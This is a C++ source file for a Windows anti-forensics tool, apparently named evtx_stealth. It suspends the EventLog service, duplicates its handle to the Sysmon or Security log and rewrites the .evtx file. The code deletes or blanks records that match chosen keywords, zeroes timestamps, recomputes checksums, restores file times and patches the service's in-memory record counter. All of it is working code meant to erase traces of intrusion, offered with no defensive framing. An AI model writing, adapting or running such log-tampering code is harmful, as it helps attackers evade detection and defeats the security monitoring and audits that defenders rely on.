#include "evtx_stealth.hpp"
#include <algorithm>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ntdll.lib")

static const UINT32 bloco  = 65536;
static const UINT32 hbloco = 4096;
static const UINT32 magic  = 0x00002A2A;
static const UINT32 rstart = 0x200;

typedef EVT_HANDLE(WINAPI* q_t) (EVT_HANDLE, LPCWSTR, LPCWSTR, DWORD);
typedef EVT_HANDLE(WINAPI* rc_t)(DWORD, LPCWSTR*, DWORD);
typedef BOOL(WINAPI* nx_t)(EVT_HANDLE, DWORD, PEVT_HANDLE, DWORD, DWORD, PDWORD);
typedef BOOL(WINAPI* rd_t)(EVT_HANDLE, EVT_HANDLE, DWORD, DWORD, PVOID, PDWORD, PDWORD);
typedef BOOL(WINAPI* cl_t)(EVT_HANDLE);

static q_t  q  = nullptr;
static rc_t rc = nullptr;
static nx_t nx = nullptr;
static rd_t rd = nullptr;
static cl_t cl = nullptr;

static bool apis() {
    HMODULE h = LoadLibraryW(L"wevtapi.dll");
    if (!h) return false;
    q  = (q_t) GetProcAddress(h, "EvtQuery");
    rc = (rc_t)GetProcAddress(h, "EvtCreateRenderContext");
    nx = (nx_t)GetProcAddress(h, "EvtNext");
    rd = (rd_t)GetProcAddress(h, "EvtRender");
    cl = (cl_t)GetProcAddress(h, "EvtClose");
    return q && rc && nx && rd && cl;
}

evtx::evtx() : ok(false), pid(0), hproc(NULL), hevt(NULL) {
    memset(ctab, 0, sizeof(ctab));
}

evtx::~evtx() { fecha(); }

bool evtx::abre() {
    return abre(std::wstring(L"Microsoft-Windows-Sysmon/Operational"));
}

bool evtx::abre(const std::wstring& c) {
    if (ok) return true;
    canal = c;
    init_crc();

    if (!apis())  return false;
    if (!priv())  return false;

    pid = pid_ev();
    if (!pid) return false;

    hproc = OpenProcess(PROCESS_DUP_HANDLE | PROCESS_SUSPEND_RESUME, FALSE, pid);
    if (!hproc) return false;

    hevt = dup_hdl(sub_hdl(canal));
    if (!hevt) {
        CloseHandle(hproc);
        hproc = NULL;
        return false;
    }

    ok = true;
    return true;
}

int evtx::limpa(const std::wstring& kw) {
    if (!ok) return 0;
    std::vector<std::wstring> v = { kw };
    for (int i = 0; i < 5; i++) {
        if (i > 0) Sleep(3000);
        auto s = ids(v, 0);
        if (s.empty()) continue;
        int n = proc(s, v);
        if (n > 0) return n;
        Sleep(2000);
    }
    return 0;
}

int evtx::limpa(const std::wstring& a, const std::wstring& b) {
    if (!ok) return 0;
    std::vector<std::wstring> v = { a, b };
    for (int i = 0; i < 5; i++) {
        if (i > 0) Sleep(3000);
        auto s = ids(v, 1);
        if (s.empty()) continue;
        int n = proc(s, v);
        if (n > 0) return n;
        Sleep(2000);
    }
    return 0;
}

int evtx::limpa(const std::vector<std::wstring>& kws) {
    if (!ok || kws.empty()) return 0;
    for (int i = 0; i < 5; i++) {
        if (i > 0) Sleep(3000);
        auto s = ids(kws, 0);  
        if (s.empty()) continue;
        int n = proc(s, kws);  
        if (n > 0) return n;
        Sleep(2000);
    }
    return 0;
}

void evtx::espera(DWORD ms) { Sleep(ms); }

void evtx::fecha() {
    if (hevt)  { CloseHandle(hevt);  hevt  = NULL; }
    if (hproc) { CloseHandle(hproc); hproc = NULL; }
    ok = false;
}

bool evtx::priv() {
    HANDLE tok = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return false;

    LUID lu = {};
    if (!LookupPrivilegeValueW(NULL, L"SeDebugPrivilege", &lu)) {
        CloseHandle(tok);
        return false;
    }

    TOKEN_PRIVILEGES tp = {};
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = lu;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    BOOL  r = AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), NULL, NULL);
    DWORD e = GetLastError();
    CloseHandle(tok);
    return r && e == ERROR_SUCCESS;
}

DWORD evtx::pid_ev() {
    SC_HANDLE m = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    if (!m) return 0;

    SC_HANDLE s = OpenServiceW(m, L"EventLog", SERVICE_QUERY_STATUS);
    if (!s) { CloseServiceHandle(m); return 0; }

    SERVICE_STATUS_PROCESS ss = {};
    DWORD n = 0;
    QueryServiceStatusEx(s, SC_STATUS_PROCESS_INFO, (LPBYTE)&ss, sizeof(ss), &n);

    CloseServiceHandle(s);
    CloseServiceHandle(m);
    return (ss.dwCurrentState == SERVICE_RUNNING) ? ss.dwProcessId : 0;
}

HANDLE evtx::dup_hdl(const std::wstring& sub) {
    ULONG    sz = 1 << 20;
    PVOID    b  = nullptr;
    NTSTATUS st;

    do {
        PVOID nb = realloc(b, sz);
        if (!nb) { free(b); return NULL; }
        b = nb;
        st = NtQuerySystemInformation((ULONG)hcls, b, sz, nullptr);
        if (st == stlen) sz *= 2;
    } while (st == stlen);

    if (!NT_SUCCESS(st)) { free(b); return NULL; }

    auto*        list = (hi*)b;
    ULONG        obsz = 0x10000;
    PVOID        ob   = malloc(obsz);
    HANDLE       hr   = NULL;
    std::wstring ext(L".evtx");

    for (ULONG i = 0; i < list->cnt; i++) {
        auto& e = list->ent[i];
        if (e.pid != (USHORT)pid) continue;

        HANDLE hd = NULL;
        st = NtDuplicateObject(
            hproc, (HANDLE)(ULONG_PTR)e.val,
            (HANDLE)-1, &hd,
            (ACCESS_MASK)0, (ULONG)0, (ULONG)DUPLICATE_SAME_ACCESS);
        if (!NT_SUCCESS(st) || !hd) continue;

        memset(ob, 0, obsz);
        ULONG n = 0;
        st = NtQueryObject(hd, (ULONG)ocls, ob, obsz, &n);
        if (!NT_SUCCESS(st)) { CloseHandle(hd); continue; }

        auto* u = (ustr*)ob;
        if (!u->buf || u->len == 0) { CloseHandle(hd); continue; }

        std::wstring name(u->buf, u->len / sizeof(WCHAR));
        if (name.find(sub) != std::wstring::npos &&
            name.find(ext) != std::wstring::npos)
        {
            hr = hd;
            break;
        }
        CloseHandle(hd);
    }

    free(ob);
    free(b);
    return hr;
}

std::wstring evtx::sub_hdl(const std::wstring& c) {
    if (c.find(L"Security") != std::wstring::npos) return std::wstring(L"Security");
    if (c.find(L"Sysmon")   != std::wstring::npos) return std::wstring(L"Sysmon");
    size_t sl = c.rfind(L'/');
    if (sl == std::wstring::npos) sl = c.rfind(L'\\');
    return (sl != std::wstring::npos) ? c.substr(0, sl) : c;
}

void evtx::init_crc() {
    for (UINT32 i = 0; i < 256; i++) {
        UINT32 c = i;
        for (int j = 0; j < 8; j++)
            c = (c >> 1) ^ ((c & 1) ? 0xEDB88320u : 0u);
        ctab[i] = c;
    }
}

UINT32 evtx::crc(const BYTE* d, size_t n, UINT32 init) {
    UINT32 c = init;
    for (size_t i = 0; i < n; i++)
        c = (c >> 8) ^ ctab[(c ^ d[i]) & 0xFF];
    return c ^ 0xFFFFFFFF;
}

UINT32 evtx::crcp(const BYTE* d, size_t n, UINT32 c) {
    for (size_t i = 0; i < n; i++)
        c = (c >> 8) ^ ctab[(c ^ d[i]) & 0xFF];
    return c;
}

void evtx::crc_ch(BYTE* data) {
    auto* h = (ch*)data;
    UINT32 e = h->fso;
    if (e > rstart && e <= bloco)
        h->rcrc = crc(data + rstart, e - rstart);
    else
        h->rcrc = 0;
    h->crc = 0;
    UINT32 c = crcp(data, 0x78);
    c = crcp(data + 0x80, 0x180, c);
    h->crc = c ^ 0xFFFFFFFF;
}

void evtx::crc_fh(BYTE* data) {
    auto* h = (fh*)data;
    h->crc = crc(data, 0x78);
}

bool evtx::tem(const std::wstring& hay, const std::wstring& ndl) {
    if (ndl.empty()) return true;
    if (hay.size() < ndl.size()) return false;
    auto it = std::search(hay.begin(), hay.end(),
        ndl.begin(), ndl.end(),
        [](wchar_t a, wchar_t b) { return towlower(a) == towlower(b); });
    return it != hay.end();
}

std::set<UINT64> evtx::ids(const std::vector<std::wstring>& kw, int mode) {
    std::set<UINT64> out;
    if (kw.empty()) return out;

    EVT_HANDLE hq = q(NULL, canal.c_str(), L"*",
        EvtQueryChannelPath | EvtQueryReverseDirection);
    if (!hq) return out;

    LPCWSTR    prop[] = { L"Event/System/EventRecordID" };
    EVT_HANDLE hc = rc(1, prop, EvtRenderContextValues);
    if (!hc) { cl(hq); return out; }

    EVT_HANDLE         evs[256];
    DWORD              got = 0;
    std::vector<WCHAR> buf(65536);

    while (nx(hq, 256, evs, 5000, 0, &got)) {
        for (DWORD i = 0; i < got; i++) {
            DWORD used = 0, cnt = 0;

            BOOL r = rd(NULL, evs[i], EvtRenderEventXml,
                (DWORD)(buf.size() * sizeof(WCHAR)),
                (PVOID)buf.data(), &used, &cnt);

            if (!r && GetLastError() == ERROR_INSUFFICIENT_BUFFER) {
                buf.resize(used / sizeof(WCHAR) + 1);
                r = rd(NULL, evs[i], EvtRenderEventXml,
                    (DWORD)(buf.size() * sizeof(WCHAR)),
                    (PVOID)buf.data(), &used, &cnt);
            }

            if (r) {
                std::wstring xml(buf.data(), used / sizeof(WCHAR));
                bool m = false;

                if (mode == 0) {
                    for (auto& k : kw)
                        if (tem(xml, k)) { m = true; break; }
                } else {
                    m = true;
                    for (auto& k : kw)
                        if (!tem(xml, k)) { m = false; break; }
                }

                if (m) {
                    BYTE  rb[64] = {};
                    DWORD ru = 0, rc2 = 0;
                    if (rd(hc, evs[i], EvtRenderEventValues,
                        sizeof(rb), (PVOID)rb, &ru, &rc2))
                    {
                        auto* pv = (PEVT_VARIANT)rb;
                        if (pv->Type == EvtVarTypeUInt64)
                            out.insert(pv->UInt64Val);
                    }
                }
            }

            cl(evs[i]);
        }
    }

    cl(hc);
    cl(hq);
    return out;
}

int evtx::patch_kw(BYTE* payload, UINT32 size, const std::vector<std::wstring>& kws) {
    int hits = 0;
    for (const auto& kw : kws) {
        if (kw.empty()) continue;
        UINT32 klen = (UINT32)(kw.size() * sizeof(WCHAR));
        if (klen == 0 || klen > size) continue;
        for (UINT32 i = 0; i + klen <= size; ) {
            if (memcmp(payload + i, kw.data(), klen) == 0) {
                for (size_t j = 0; j < kw.size(); j++)
                    *(WCHAR*)(payload + i + j * sizeof(WCHAR)) = L' ';
                hits++;
                i += klen;
            } else {
                i++;
            }
        }
    }
    return hits;
}

int evtx::zero_ts(BYTE* payload, UINT32 psz, UINT64 ts) {
    if (ts == 0 || psz < 8) return 0;
    int hits = 0;
    for (UINT32 i = 0; i + 8 <= psz; i++) {
        UINT64 v;
        memcpy(&v, payload + i, 8);
        if (v == ts) {
            memset(payload + i, 0, 8);
            hits++;
            i += 7;
        }
    }
    return hits;
}

int evtx::patch_ch(BYTE* data, const std::set<UINT64>& tg, const std::vector<std::wstring>& kws, UINT64& new_lri_out) {
    constexpr UINT32 hsz = sizeof(rh);
    auto* h = (ch*)data;
    UINT32 end = h->fso;
    if (end <= rstart || end > bloco) return 0;

    struct RI { UINT32 off, sz; UINT64 rid; bool del; };
    std::vector<RI> recs;
    UINT32 o = rstart;
    while (o + hsz <= end) {
        auto* r = (rh*)(data + o);
        if (r->magic != magic) break;
        if (r->sz < hsz + 4)  break;
        if (o + r->sz > end)  break;
        if (*(UINT32*)(data + o + r->sz - 4) != r->sz) break;
        recs.push_back({o, r->sz, r->rid, tg.count(r->rid) != 0});
        o += r->sz;
    }
    if (recs.empty()) { new_lri_out = h->lri; return 0; }

    
    std::vector<UINT32> tmpl_entries;
    for (UINT32 i = 128; i + 4 <= 512; i += 4) {
        UINT32 v; memcpy(&v, data + i, 4);
        if (v >= rstart && v < end) tmpl_entries.push_back(v);
    }
    
    for (auto& ri : recs) {
        if (!ri.del) continue;
        for (UINT32 tv : tmpl_entries) {
            if (tv >= ri.off && tv < ri.off + ri.sz) { ri.del = false; break; }
        }
    }

    
    int blanked = 0;
    for (auto& ri : recs) {
        if (!tg.count(ri.rid)) continue;
        BYTE*  p   = data + ri.off + hsz;
        UINT32 psz = ri.sz - hsz - 4;
        int kh = patch_kw(p, psz, kws);
        int th = zero_ts (p, psz, ((rh*)(data + ri.off))->ts);
        if (kh > 0 || th > 0) blanked++;
    }

    int deleted = 0;
    for (auto& ri : recs) if (ri.del) deleted++;

    if (deleted == 0) {
        new_lri_out = h->lri;
        if (blanked > 0) crc_ch(data);
        return blanked;
    }

    
    struct Move { UINT32 old_off, new_off, sz; };
    std::vector<Move> moved;
    {
        UINT32 wo2 = rstart;
        for (auto& ri : recs) {
            if (ri.del) continue;
            if (wo2 != ri.off) moved.push_back({ri.off, wo2, ri.sz});
            wo2 += ri.sz;
        }
    }
    UINT32 wo = rstart;
    for (auto& ri : recs) {
        if (ri.del) continue;
        if (wo != ri.off) memmove(data + wo, data + ri.off, ri.sz);
        wo += ri.sz;
    }
    UINT32 old_fso = end;
    memset(data + wo, 0, old_fso - wo);

    
    
    for (UINT32 i = 128; i + 4 <= 512; i += 4) {
        UINT32 v; memcpy(&v, data + i, 4);
        if (v < rstart || v >= old_fso) continue;
        for (auto& m : moved) {
            if (v >= m.old_off && v < m.old_off + m.sz) {
                UINT32 nv = v - m.old_off + m.new_off;
                memcpy(data + i, &nv, 4);
                break;
            }
        }
    }

    
    h->fso  = wo;
    UINT64 new_fri = 0;
    new_lri_out    = 0;
    for (auto& ri : recs) {
        if (ri.del) continue;
        if (new_fri == 0) new_fri = ri.rid;
        new_lri_out = ri.rid;
    }
    if (wo > rstart) {
        h->fri = h->frn = new_fri ? new_fri : h->fri;
        h->lri = h->lrn = new_lri_out ? new_lri_out : h->lri;
        UINT32 last_off = rstart, co2 = rstart;
        while (co2 + hsz <= wo) {
            auto* r2 = (rh*)(data + co2);
            if (r2->magic != magic || co2 + r2->sz > wo) break;
            last_off = co2;
            co2 += r2->sz;
        }
        h->ldo = last_off;
    } else {
        h->frn = h->fri = 0;
        h->lrn = h->lri = 0;
        h->ldo = 0;
    }

    crc_ch(data);
    return blanked + deleted;
}

int evtx::proc(const std::set<UINT64>& tg, const std::vector<std::wstring>& kws) {
    if (tg.empty() || !hproc) return 0;

    NTSTATUS st = NtSuspendProcess(hproc);
    if (!NT_SUCCESS(st)) return 0;

    Sleep(150);

    if (hevt) { CloseHandle(hevt); hevt = NULL; }
    hevt = dup_hdl(sub_hdl(canal));
    if (!hevt) { NtResumeProcess(hproc); return 0; }

    LARGE_INTEGER fs = {};
    if (!GetFileSizeEx(hevt, &fs)) { NtResumeProcess(hproc); return 0; }

    size_t total = (size_t)fs.QuadPart;
    std::vector<BYTE> data(total);
    LARGE_INTEGER z = {};
    SetFilePointerEx(hevt, z, nullptr, FILE_BEGIN);

    size_t lido = 0;
    while (lido < total) {
        DWORD want = (DWORD)min(total - lido, (size_t)0x100000);
        DWORD got = 0;
        if (!ReadFile(hevt, data.data() + lido, want, &got, nullptr) || got == 0) {
            NtResumeProcess(hproc);
            return 0;
        }
        lido += got;
    }

    auto* f = (fh*)data.data();
    if (memcmp(f->magic, "ElfFile\0", 8) != 0) { NtResumeProcess(hproc); return 0; }

    
    UINT64 old_ctr = 0;
    {
        UINT32 co2 = hbloco;
        while (co2 + bloco <= lido) {
            auto* h2 = (ch*)(data.data() + co2);
            if (memcmp(h2->magic, "ElfChnk\0", 8) == 0 && h2->lri > old_ctr)
                old_ctr = h2->lri;
            co2 += bloco;
        }
        if (old_ctr) old_ctr++; 
    }

    int    tot = 0;
    UINT32 co  = hbloco;
    while (co + bloco <= lido) {
        BYTE* c = data.data() + co;
        auto* h = (ch*)c;
        if (memcmp(h->magic, "ElfChnk\0", 8) != 0) { co += bloco; continue; }
        UINT64 chunk_lri = 0;
        int r = patch_ch(c, tg, kws, chunk_lri);
        if (r > 0) tot += r;
        co += bloco;
    }

    if (tot > 0) {
        f->flags = 0;
        crc_fh(data.data());

        FILETIME tc = {}, ta = {}, tw = {};
        GetFileTime(hevt, &tc, &ta, &tw);

        SetFilePointerEx(hevt, z, nullptr, FILE_BEGIN);
        size_t wr = 0;
        while (wr < lido) {
            DWORD want = (DWORD)min(lido - wr, (size_t)0x100000);
            DWORD got  = 0;
            if (!WriteFile(hevt, data.data() + wr, want, &got, nullptr)) break;
            wr += got;
        }
        FlushFileBuffers(hevt);
        SetFileTime(hevt, &tc, &ta, &tw);
    }
    (void)old_ctr;

    NtResumeProcess(hproc);
    return tot;
}

void evtx::renumber(BYTE* data, size_t total, UINT64& out_last_rid) {
    constexpr UINT32 hsz = sizeof(rh);
    out_last_rid = 0;

    
    UINT64 first_rid = 0;
    {
        UINT32 co2 = hbloco;
        while (co2 + bloco <= total) {
            auto* h2 = (ch*)(data + co2);
            if (memcmp(h2->magic, "ElfChnk\0", 8) == 0 && h2->fso > rstart && h2->fso <= bloco) {
                UINT32 o2 = rstart;
                auto* r2 = (rh*)(data + co2 + o2);
                if (r2->magic == magic && r2->sz >= hsz + 4) {
                    first_rid = r2->rid;
                    break;
                }
            }
            co2 += bloco;
        }
    }
    if (first_rid == 0) return;
    UINT64 next = first_rid;

    UINT32 co = hbloco;
    while (co + bloco <= total) {
        BYTE* c = data + co;
        auto* h = (ch*)c;
        if (memcmp(h->magic, "ElfChnk\0", 8) != 0) { co += bloco; continue; }

        UINT32 end = h->fso;
        if (end <= rstart || end > bloco) { co += bloco; continue; }

        UINT64 fri2 = 0, lri2 = 0;
        UINT32 o    = rstart;
        while (o + hsz <= end) {
            auto* r = (rh*)(c + o);
            if (r->magic != magic)           break;
            if (r->sz < hsz + 4)             break;
            if (o + r->sz > end)             break;
            if (*(UINT32*)(c + o + r->sz - 4) != r->sz) break;
            r->rid = next;
            if (fri2 == 0) fri2 = next;
            lri2         = next;
            out_last_rid = next;
            next++;
            o += r->sz;
        }

        
        
        if (fri2) {
            h->fri = fri2;
            h->lri = lri2;
        }
        crc_ch(c);
        co += bloco;
    }
}

bool evtx::patch_counter(UINT64 old_ctr, UINT64 new_ctr) {
    if (old_ctr == 0 || new_ctr == 0 || old_ctr == new_ctr) return false;

    HANDLE hp = OpenProcess(
        PROCESS_VM_READ | PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION,
        FALSE, pid);
    if (!hp) return false;

    
    static const WCHAR ch_str[] = L"Microsoft-Windows-Sysmon/Operational";
    const SIZE_T ch_bytes = (wcslen(ch_str)) * sizeof(WCHAR);
    std::vector<UINT64> str_addrs;

    MEMORY_BASIC_INFORMATION mbi{};
    for (LPVOID a = nullptr; VirtualQueryEx(hp, a, &mbi, sizeof(mbi));
         a = (LPVOID)((ULONG_PTR)mbi.BaseAddress + mbi.RegionSize))
    {
        if (mbi.State  != MEM_COMMIT)   continue;
        if (mbi.Protect & PAGE_GUARD)   continue;
        if (mbi.Protect & PAGE_NOACCESS) continue;
        if (mbi.RegionSize > 64u * 1024 * 1024) continue;
        if (!(mbi.Protect & (PAGE_READONLY | PAGE_READWRITE |
                             PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE))) continue;

        std::vector<BYTE> buf(mbi.RegionSize);
        SIZE_T rd2 = 0;
        if (!ReadProcessMemory(hp, mbi.BaseAddress, buf.data(), mbi.RegionSize, &rd2)
            || rd2 < ch_bytes) continue;

        for (SIZE_T i = 0; i + ch_bytes <= rd2; i++) {
            if (memcmp(buf.data() + i, ch_str, ch_bytes) == 0)
                str_addrs.push_back((UINT64)(ULONG_PTR)mbi.BaseAddress + i);
        }
    }

    if (str_addrs.empty()) { CloseHandle(hp); return false; }

    
    UINT64 best = 0;
    int    hits = 0;

    for (LPVOID a = nullptr; VirtualQueryEx(hp, a, &mbi, sizeof(mbi));
         a = (LPVOID)((ULONG_PTR)mbi.BaseAddress + mbi.RegionSize))
    {
        if (mbi.State  != MEM_COMMIT)   continue;
        if (mbi.Protect & PAGE_GUARD)   continue;
        if (!(mbi.Protect & (PAGE_READWRITE | PAGE_EXECUTE_READWRITE))) continue;
        if (mbi.RegionSize > 64u * 1024 * 1024) continue;

        std::vector<BYTE> buf(mbi.RegionSize);
        SIZE_T rd2 = 0;
        if (!ReadProcessMemory(hp, mbi.BaseAddress, buf.data(), mbi.RegionSize, &rd2)
            || rd2 < 8) continue;

        for (SIZE_T i = 0; i + 8 <= rd2; i += 8) {
            UINT64 val;
            memcpy(&val, buf.data() + i, 8);
            if (val != old_ctr) continue;

            UINT64 va = (UINT64)(ULONG_PTR)mbi.BaseAddress + i;

            
            SIZE_T lo = (i >= 1024) ? i - 1024 : 0;
            SIZE_T hi2 = (rd2 - i < 1024) ? rd2 : i + 1024;
            bool prox = false;
            for (SIZE_T j = lo; j + 8 <= hi2; j += 8) {
                UINT64 ptr;
                memcpy(&ptr, buf.data() + j, 8);
                for (UINT64 sa : str_addrs) {
                    if (ptr >= sa && ptr < sa + 256) { prox = true; break; }
                }
                if (prox) break;
            }
            if (!prox) continue;

            best = va;
            hits++;
        }
    }

    bool ok2 = false;
    if (hits == 1 && best != 0) {
        UINT64 verify = 0; SIZE_T rd3 = 0;
        ReadProcessMemory(hp, (LPCVOID)best, &verify, 8, &rd3);
        if (verify == old_ctr) {
            SIZE_T wr = 0;
            ok2 = WriteProcessMemory(hp, (LPVOID)best, &new_ctr, 8, &wr) && wr == 8;
        }
    }

    CloseHandle(hp);
    return ok2;
}
